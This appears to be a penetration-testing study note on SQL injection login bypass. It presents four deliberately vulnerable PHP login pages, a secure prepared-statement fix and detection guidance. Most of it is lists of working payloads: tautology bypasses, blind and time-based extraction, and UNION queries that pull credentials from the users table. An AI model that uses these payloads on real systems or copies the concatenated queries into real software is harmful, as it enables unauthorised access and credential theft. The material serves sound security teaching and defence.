# Authentication Bypass - SQL Injection

## login-1.php

```bash
vim login-1.php
```

```php
<?php

    // Include database connection file
    include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <title>User Login</title>
</head>
<body>

  <div style=" margin-top:70px; font-size:23px; text-align:center">
      <h1><span class="style4">User Login</span> <br>
      <font size="3" color="#666666">

    <!-- Login form submitting to the same page using PHP_SELF -->
    <!-- VULNERABILITY: PHP_SELF can be exploited for XSS attacks -->
    <form action="<?php echo $_SERVER['PHP_SELF']; ?>" method="POST">

        Username: <input type="text" name="username" value="" /> <br />
        Password: <input type="text" name="password" value="" /> <br />
        <input type="submit" name="Login" value="Login" />

    </form>

        <?php

          // Check if both username and password are submitted
          if (isset($_POST['username']) && isset($_POST['password'])) {

            // VULNERABILITY: Direct assignment of POST data without sanitization
            // Attacker can inject SQL code through both username and password fields
            $username=$_POST['username'];
            $password=$_POST['password'];

            // CRITICAL VULNERABILITY: SQL Injection in authentication query
            // Both $username and $password are directly concatenated into the query
            // This allows authentication bypass and blind SQL injection
            //
            // Authentication Bypass Examples:
            // Username: admin' OR '1'='1'-- -
            // Password: anything
            //
            // Boolean-based Blind SQL Injection Examples:
            // Username: admin' AND LENGTH(DATABASE())=9-- -
            // Password: (empty)
            //
            // Time-based Blind SQL Injection Examples:
            // Username: admin' AND SLEEP(10)-- -
            // Password: (empty)
            $query = "SELECT name, password FROM users WHERE name='$username' and password='$password' LIMIT 0,1";

            // Query display commented out (good for production)
            // But underlying vulnerability remains
            //echo $query . "</br>";

            // Execute the vulnerable query
            $result = mysqli_query($connection, $query);

            // ERROR-BASED SQL INJECTION INFORMATION LEAKAGE:
            // If query fails, detailed MySQL error is displayed to user
            // This helps attacker understand database structure and refine attacks
            // Example: Injecting ' reveals column names and table structure
            if (!$result) {

                  die("Database Query Failed: " . mysqli_error($connection));
            }

            // BOOLEAN-BASED BLIND SQL INJECTION EXPLOITATION POINT:
            // Different behavior based on query results:
            // - If query returns rows: displays user data
            // - If query returns no rows: displays "Invalid username or password"
            //
            // Attacker can use this behavioral difference to extract data:
            // Username: admin' AND ASCII(SUBSTR(DATABASE(),1,1))=97-- -
            // - If TRUE: displays user data
            // - If FALSE: displays error message
            if (mysqli_num_rows($result) > 0) {
                while ($row = mysqli_fetch_assoc($result)) {
                    echo '<font color= "#0000ff">';
                    // INFORMATION DISCLOSURE: Displays password in plain text
                    // Passwords should NEVER be displayed, even to authenticated users
                    echo 'Your Name:'. ' - ' . $row['name'];
                    echo "<br>";
                    echo 'Your Password:' . ' - ' . $row['password'];
                    echo "</font>";
                }
            } else {
                // Error message for failed login
                // This message difference enables boolean-based blind SQL injection
                echo '<font color= "#ff0000">Invalid username or password</font>';
            }
          } else {
              // Initial page load message
              echo '<font color= "#ff0000">Please enter username and password</font>';
          }

        ?>

           </font> </h1>
  </div>
  </br></br></br>

</body>
</html>
```


### Multiple Vulnerabilities Identified

#### 1. SQL Injection (Authentication Bypass)

```sql
admin' OR '1'='1'-- -
```

```sql
Username: admin' OR '1'='1'-- -
Password: (anything)

Resulting query: SELECT name, password FROM users WHERE name='admin' OR '1'='1'-- -' and password='...'
The OR '1'='1' makes the condition always true, bypassing authentication
```


#### 2. Boolean-Based Blind SQL Injection

```sql
admin' AND LENGTH(DATABASE())=9-- -
```

```sql
Username: admin' AND LENGTH(DATABASE())=9-- -
Password: (empty)
```

> If TRUE: User data displayed

> If FALSE: "Invalid username or password" displayed


#### 3. Time-Based Blind SQL Injection

```sql
admin' AND SLEEP(10)-- -
```

```sql
Username: admin' AND SLEEP(10)-- -
Password: (empty)
```

> Response delayed by 10 seconds if injection successful

> Attacker can extract data by timing responses


#### 4. Error-Based SQL Injection

```sql
admin'
```

```sql
Username: admin'
Password: (empty)
```

> MySQL error message reveals database structure information


#### 5. Information Disclosure

- Passwords displayed in plain text after login
- Should be hashed and never displayed


#### 6. XSS Vulnerability (PHP_SELF)

- `$_SERVER['PHP_SELF']` can be exploited for reflected XSS
- Should use a fixed action URL or sanitize PHP_SELF


### Payloads

- Authentication Bypass

```sql
admin' OR '1'='1'-- -
```

```sql
admin' OR 1=1# -
```

```sql
' OR '1'='1
```

```sql
' OR '1'='1' -- -
```

```sql
admin'-- -
```

- Extract Database Name Length

```sql
admin' AND LENGTH(DATABASE())=1-- -
```

```sql
admin' AND LENGTH(DATABASE())=2-- -
```

- Extract Database Name Character-by-Character

```sql
admin' AND ASCII(SUBSTR(DATABASE(),1,1))=97-- -
```

```sql
admin' AND ASCII(SUBSTR(DATABASE(),1,1))=98-- -
```

- Time-Based Extraction

```sql
admin' AND IF(LENGTH(DATABASE())=9, SLEEP(5), 0)-- -
```

```sql
admin' AND IF(ASCII(SUBSTR(DATABASE(),1,1))=97, SLEEP(5), 0)-- -
```

- Extract Table Names

```sql
Username: admin' UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema=DATABASE()-- -
```

- Ends the query and comments out the rest of the SQL statement.

```sql
' -- -
```

- Attempts to order the result set by the second column.  Can reveal number of columns or cause errors revealing database structure.


```sql
' order by 2 -- -
```

- Uses `UNION` to append the current database user to the result set.

```sql
' union all select 1,2,3,4,5,6,7,8 -- -
```

```sql
' union all select 1,2 -- -
```

```sql
' union all select current_user(), 2 -- -
```
  
- Selects a dummy value and the current database name.

```sql
' union all select 1, database() -- -
```
  
- Injects current user and database name into query result.

```sql
' union all select current_user(), database() -- -
```
  
- Attempts to extract email and password from `users` table, limited to first record. Very dangerous as it exposes sensitive user credentials.

```sql
' union all select email, password from users limit 0,1 -- -
```


#### Secure Code Fix

```php
<?php
    include("connection.php");

    if (isset($_POST['username']) && isset($_POST['password'])) {
        $username = $_POST['username'];
        $password = $_POST['password'];

        // Use prepared statement with parameter binding
        $stmt = mysqli_prepare($connection, "SELECT name, password FROM users WHERE name=? LIMIT 0,1");
        mysqli_stmt_bind_param($stmt, "s", $username);
        mysqli_stmt_execute($stmt);
        $result = mysqli_stmt_get_result($stmt);

        if ($row = mysqli_fetch_assoc($result)) {
            // Verify password using password_verify() if using password_hash()
            if (password_verify($password, $row['password'])) {
                echo "Login successful! Welcome " . htmlspecialchars($row['name']);
                // Never display passwords
            } else {
                echo "Invalid credentials";
            }
        } else {
            echo "Invalid credentials";
        }

        mysqli_stmt_close($stmt);
    }
?>

<form action="" method="POST">
    Username: <input type="text" name="username" required /> <br />
    Password: <input type="password" name="password" required /> <br />
    <input type="submit" name="Login" value="Login" />
</form>
```

## login-2.php

```bash
vim login-2.php
```

```php
<?php

    // Include database connection file
    include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <title>User Login</title>
</head>
<body>

  <div style=" margin-top:70px; font-size:23px; text-align:center">
      <h1><span class="style4">User Login</span> <br>
      <font size="3" color="#666666">


    <form action="<?php echo $_SERVER['PHP_SELF']; ?>" method="POST">

        Username: <input type="text" name="username" value="" /> <br />
        Password: <input type="text" name="password" value="" /> <br />
        <input type="submit" name="Login" value="Login" />

    </form>

        <?php

          if (isset($_POST['username']) && isset($_POST['password'])) {

            // Get username and password from POST request
            $username=$_POST['username'];
            $password=$_POST['password'];

            // Wrap user input in double quotes (This does NOT prevent SQL injection)
            $username2='"' . $username . '"';
            $password2='"' . $password . '"';

            // Vulnerable query: user input directly interpolated
            // Example malicious input:
            // username = "admin" OR "1"="1
            // This results in:
            // SELECT name, password FROM users WHERE name="admin" OR "1"="1" and password="..."
            // Which is always true and can bypass authentication
            $query = "SELECT name, password FROM users WHERE name=$username2 and password=$password2 LIMIT 0,1";

            // Debugging output of SQL query (commented out)
            //echo $query . "</br>";

            // Execute query
            $result = mysqli_query($connection, $query);

            // On query failure, display MySQL error (information leakage vulnerability)
            if (!$result) {

                  die("Database Query Failed: " . mysqli_error($connection));
            }

            // If query returns rows, display user info (including plain passwords)
            if (mysqli_num_rows($result) > 0) {
                while ($row = mysqli_fetch_assoc($result)) {
                    echo '<font color= "#0000ff">';
                    echo 'Your Name:'. ' - ' . $row['name'];
                    echo "<br>";
                    echo 'Your Password:' . ' - ' . $row['password'];
                    echo "</font>";
                }
            } else {
                // Otherwise, display invalid login message
                echo '<font color= "#ff0000">Invalid username or password</font>';
            }
          } else {
              // Prompt user to enter credentials if form not submitted yet
              echo '<font color= "#ff0000">Please enter username and password</font>';
          }

        ?>

           </font> </h1>
  </div>
  </br></br></br>

</body>
</html>
```

### Payloads for Double Quote

- Authentication Bypass

```sql
admin" OR "1"="1"-- -
```

```sql
admin" OR 1=1 # -
```

```sql
" OR "1"="1
```

```sql
" OR "1"="1" -- -
```

```sql
admin"--
```

- Extract Database Name Length

```sql
admin" AND LENGTH(DATABASE())=7 -- -
```

```sql
admin" AND LENGTH(DATABASE())=9 -- -
```

- Extract Database Name Character-by-Character

```sql
admin" AND ASCII(SUBSTR(DATABASE(),1,1))=115 -- -
```

```sql
admin" AND ASCII(SUBSTR(DATABASE(),2,1))=113 -- -
```

- Time-Based Extraction

```sql
admin" AND IF(ASCII(SUBSTR(DATABASE(),1,1))=115, SLEEP(10), 0) -- -
```

```sql
admin" AND IF(LENGTH(DATABASE())=7, SLEEP(10), 0) -- -
```

- Ends the query and comments out the rest of the SQL statement.

```sql
" -- -
```

- Attempts to order the result set by the second column. Can reveal number of columns or cause errors revealing database structure.

```sql
" order by 2 -- -
```

- Uses `UNION` to append the current database user to the result set.

```sql
" union all select 1,2,3,4,5,6,7,8 -- -
```

```sql
" union all select 1,2 -- -
```

```sql
" union all select current_user(), 2 -- -
```
  
- Selects a dummy value and the current database name.

```sql
" union all select 1, database() -- -
```
  
- Injects current user and database name into query result.

```sql
" union all select current_user(), database() -- -
```

- Extract Table Names

```sql
admin" UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema=DATABASE() -- -
```

- Attempts to extract email and password from `users` table limited to first record. Very dangerous as it exposes sensitive user credentials.

```sql
" union all select email, password from users limit 0,1 -- -
```

## login-3.php

```bash
vim login-3.php
```

```php
<?php

    // Include database connection file
    include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <title>User Login</title>
</head>
<body>

  <div style=" margin-top:70px; font-size:23px; text-align:center">
      <h1><span class="style4">User Login</span> <br>
      <font size="3" color="#666666">

    <!-- Login form posts to same PHP page -->
    <form action="<?php echo $_SERVER['PHP_SELF']; ?>" method="POST">

        Username: <input type="text" name="username" value="" /> <br />
        Password: <input type="text" name="password" value="" /> <br />
        <input type="submit" name="Login" value="Login" />

    </form>

        <?php

          // Check for submitted username and password.
          if (isset($_POST['username']) && isset($_POST['password'])) {

            // Get form values directly.
            $username = $_POST['username'];
            $password = $_POST['password'];

            // SQL query with username and password surrounded by parentheses.
            // VULNERABILITY: User input is directly placed inside SQL query; possible SQL injection.
            // Example injection: Username: admin')--
            // Resulting query: WHERE name=('admin')-- ) and password=('...')
            // The remaining AND password clause is commented out and ignored; bypass is possible.
            //
            // Also: Parentheses do NOT prevent SQL injection—payloads should close the parentheses and inject.
            $query = "SELECT name, password FROM users WHERE name=('$username') and password=('$password') LIMIT 0,1";

            //echo $query . "</br>";  // For debugging, shows generated SQL query.

            // Execute the query.
            $result = mysqli_query($connection, $query);

            // Show error message if the query fails (information leakage).
            if (!$result) {
                  die("Database Query Failed: " . mysqli_error($connection));
            }

            // If rows returned, display user data (including plaintext password—never do this in production).
            if (mysqli_num_rows($result) > 0) {
                while ($row = mysqli_fetch_assoc($result)) {
                    echo '<font color= "#0000ff">';
                    echo 'Your Name:'. ' - ' . $row['name'];
                    echo "<br>";
                    echo 'Your Password:' . ' - ' . $row['password'];
                    echo "</font>";
                }
            } else {
                echo '<font color= "#ff0000">Invalid username or password</font>';
            }
          } else {
              echo '<font color= "#ff0000">Please enter username and password</font>';
          }

        ?>

           </font> </h1>
  </div>
  </br></br></br>

</body>
</html>
```

### Payloads for Single Quote and Closing Parenthesis Injection

- Authentication Bypass:

```sql
admin') OR '1'='1'-- -
```

```sql
admin') OR 1=1 #
```

```sql
') OR '1'='1
```

```sql
') OR '1'='1' -- -
```

```sql
admin') --  
```

- Extract Database Name Length:

```sql
admin') AND LENGTH(DATABASE())=7 -- -
```

```sql
admin') AND LENGTH(DATABASE())=9 -- -
```

- Extract Database Name Character-by-Character:

```sql
admin') AND ASCII(SUBSTR(DATABASE(),1,1))=115 -- -
```

```sql
admin') AND ASCII(SUBSTR(DATABASE(),2,1))=113 -- -
```

- Time-Based Extraction:

```sql
admin') AND IF(ASCII(SUBSTR(DATABASE(),1,1))=115, SLEEP(10), 0) -- -
```

```sql
admin') AND IF(LENGTH(DATABASE())=7, SLEEP(10), 0) -- -
```

- Ends the query and comments out the rest:

```sql
') --
```

- Attempts to order the result set by the second column (column enumeration):

```sql
') order by 2 --
```

- Uses `UNION` to append current database info:

```sql
') union all select 1,2,3,4,5,6,7,8 --
```

```sql
') union all select 1,2 --
```

```sql
') union all select current_user(), 2 --
```

- Selects a dummy value and current database name:

```sql
') union all select 1, database() --
```

- Injects current user and database name into query result:

```sql
') union all select current_user(), database() --
```

- Extract Table Names:

```sql
admin') UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema=DATABASE() -- -
```

- Attempts to extract email and password from `users` table (highly sensitive):

```sql
') union all select email, password from users limit 0,1 --
```

## login-4.php

```bash
vim login-4.php
```

```php
<?php

    // Include DB connection
    include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <title>User Login</title>
</head>
<body>

  <div style=" margin-top:70px; font-size:23px; text-align:center">
      <h1><span class="style4">User Login</span> <br>
      <font size="3" color="#666666">

    <!-- Login form posts to this page -->
    <form action="<?php echo $_SERVER['PHP_SELF']; ?>" method="POST">

        Username: <input type="text" name="username" value="" /> <br />
        Password: <input type="text" name="password" value="" /> <br />
        <input type="submit" name="Login" value="Login" />

    </form>

        <?php

          if (isset($_POST['username']) && isset($_POST['password'])) {

            $username = $_POST['username'];
            $password = $_POST['password'];

            // Inputs wrapped in double quotes and parentheses
            // This is vulnerable SQL injection syntax:
            // For inputs like admin" OR "1"="1
            $username2 = '"' . $username . '"';
            $password2 = '"' . $password . '"';

            // Query with user input directly injected inside parentheses and double quotes:
            // Example vulnerable query:
            // SELECT name, password FROM users WHERE name=("admin" OR "1"="1") and password=("anything") LIMIT 0,1;
            $query = "SELECT name, password FROM users WHERE name=($username2) and password=($password2) LIMIT 0,1";

            // Debug output disabled
            //echo $query . "</br>";

            $result = mysqli_query($connection, $query);

            if (!$result) {
                  // Displays detailed DB error (leakage)
                  die("Database Query Failed: " . mysqli_error($connection));
            }

            if (mysqli_num_rows($result) > 0) {
                while ($row = mysqli_fetch_assoc($result)) {
                    echo '<font color= "#0000ff">';
                    echo 'Your Name:'. ' - ' . $row['name'];
                    echo "<br>";
                    // SECURITY: Avoid showing passwords in plaintext
                    echo 'Your Password:' . ' - ' . $row['password'];
                    echo "</font>";
                }
            } else {
                echo '<font color= "#ff0000">Invalid username or password</font>';
            }
          } else {
              echo '<font color= "#ff0000">Please enter username and password</font>';
          }

        ?>

           </font> </h1>
  </div>
  </br></br></br>

</body>
</html>
```

### Payloads for Double Quotes and Parentheses

- Authentication Bypass

```sql
admin") OR "1"="1"-- -
```

```sql
admin") OR 1=1 #
```

```sql
") OR "1"="1
```

```sql
") OR "1"="1" -- -
```

```sql
admin") -- -
```

- Extract Database Name Length

```sql
admin") AND LENGTH(DATABASE())=7 -- -
```

```sql
admin") AND LENGTH(DATABASE())=9 -- -
```

- Extract Database Name Character-by-Character

```sql
admin") AND ASCII(SUBSTR(DATABASE(),1,1))=115 -- -
```

```sql
admin") AND ASCII(SUBSTR(DATABASE(),2,1))=113 -- -
```

- Time-Based Extraction

```sql
admin") AND IF(ASCII(SUBSTR(DATABASE(),1,1))=115, SLEEP(10), 0) -- -
```

```sql
admin") AND IF(LENGTH(DATABASE())=7, SLEEP(10), 0) -- -
```

- Ends the query and comments out the rest of the SQL statement.

```sql
") -- -
```

- Attempts to order the result set by the second column. Can reveal number of columns or cause errors revealing database structure.

```sql
") order by 2 -- -
```

- Uses `UNION` to append the current database user to the result set.

```sql
") union all select 1,2,3,4,5,6,7,8 -- -
```

```sql
") union all select 1,2 -- -
```

```sql
") union all select current_user(), 2 -- -
```
  
- Selects a dummy value and the current database name.

```sql
") union all select 1, database() -- -
```
  
- Injects current user and database name into query result.

```sql
") union all select current_user(), database() -- -
```

- Extract Table Names

```sql
admin") UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema=DATABASE() -- -
```

- Attempts to extract email and password from `users` table limited to first record. Very dangerous as it exposes sensitive user credentials.

```sql
") union all select email, password from users limit 0,1 -- -
```

> These payloads close the parentheses and double quotes properly before injecting SQL code, ensuring syntactically valid and effective injections in the context of queries like:

```sql
SELECT name, password FROM users WHERE name=("user_input") AND password=("user_input") LIMIT 0,1;
```

> Attackers use these modified payloads to bypass authentication, enumerate database structure, extract sensitive data, or cause delays (time-based injection). Proper input handling requires prepared statements or parameterized queries to prevent such exploits.


## Detection

Authentication bypass leaves a signature the rest of SQL injection does not: **a successful login that no credential could have produced.**

- **Successful authentication with a password that does not match — the decisive rule.** After the fact, the application can ask whether the submitted password verifies against the stored hash for that account. In a tautology bypass it does not, because the comparison never happened — the query returned a row regardless. Recomputing that check asynchronously on every successful login turns this into deterministic, zero-false-positive detection.

- **Login success with no matching failure history and an anomalous username.** A username field containing `'`, `--`, `#`, `/*`, `OR`, `=` or a newline that results in a **successful** authentication is unambiguous. The same content in a *failed* login is ordinary probing.

- **Query-shape anomalies in the database log.** The application issues a small, fixed set of query templates. An authentication query whose parsed shape differs from its template — extra boolean terms, a truncating comment, a `UNION` — is injection reaching the database. Where the driver supports it, log the prepared-statement identifier and alert on statements issued outside the known set.

- **Row-count anomalies.** An authentication query is expected to return zero or one row. A tautology commonly returns many, and the application takes the first. Instrument the handler to log the count and alert on anything above one — this catches the bypass even when the payload is obfuscated.

- **Sessions established for accounts that never authenticated.** Join session creation against verified-credential events. This is the retrospective sweep, and it also catches the bypass variants that leave no odd characters at all.

- **First-row account compromise.** Tautologies return the first row in the table, which is usually the oldest account — frequently `admin`. Repeated successful logins to that one account, from varied sources, with no consistent password, is the pattern.

> [!note]
> **What normal traffic looks like.** Apostrophes in usernames are legitimate — `O'Brien` exists — so character-based rules on the *failure* side are noisy. The rules above key on **success**, where the same content has no benign explanation. Keep the failure-side signature as corroboration and the success-side check as the alert.

## References

- [PortSwigger Web Security Academy — SQL injection](https://portswigger.net/web-security/sql-injection)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP WSTG — 4.7.5 Testing for SQL Injection (WSTG-INPV-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [OWASP Cheat Sheet — SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89 — Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP Top 10:2021 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [OWASP WSTG — 4.4.1 Testing for Credentials Transported over an Encrypted Channel](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/01-Testing_for_Credentials_Transported_over_an_Encrypted_Channel)
- [OWASP Cheat Sheet — Authentication](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [CWE-287 — Improper Authentication](https://cwe.mitre.org/data/definitions/287.html)
- [PHP Manual — Prepared statements and stored procedures (PDO)](https://www.php.net/manual/en/pdo.prepared-statements.php)

---

## Related
- [[SQL-Injection(SQLi)]] — parent concept note defining the vulnerability class and all injection types
- [[Authentication-Bypass-Payloads-SQL-Injection]] — sibling payload-reference list for this specific attack category
- [[Authentication-Testing]] — auth-bypass via SQLi maps directly to OWASP Authentication Testing (schema bypass)
- [[Sqlmap]] — primary tool for automating the login-bypass payloads covered in this note
- [[Web-Application-Penetration-Test]] — parent MOC
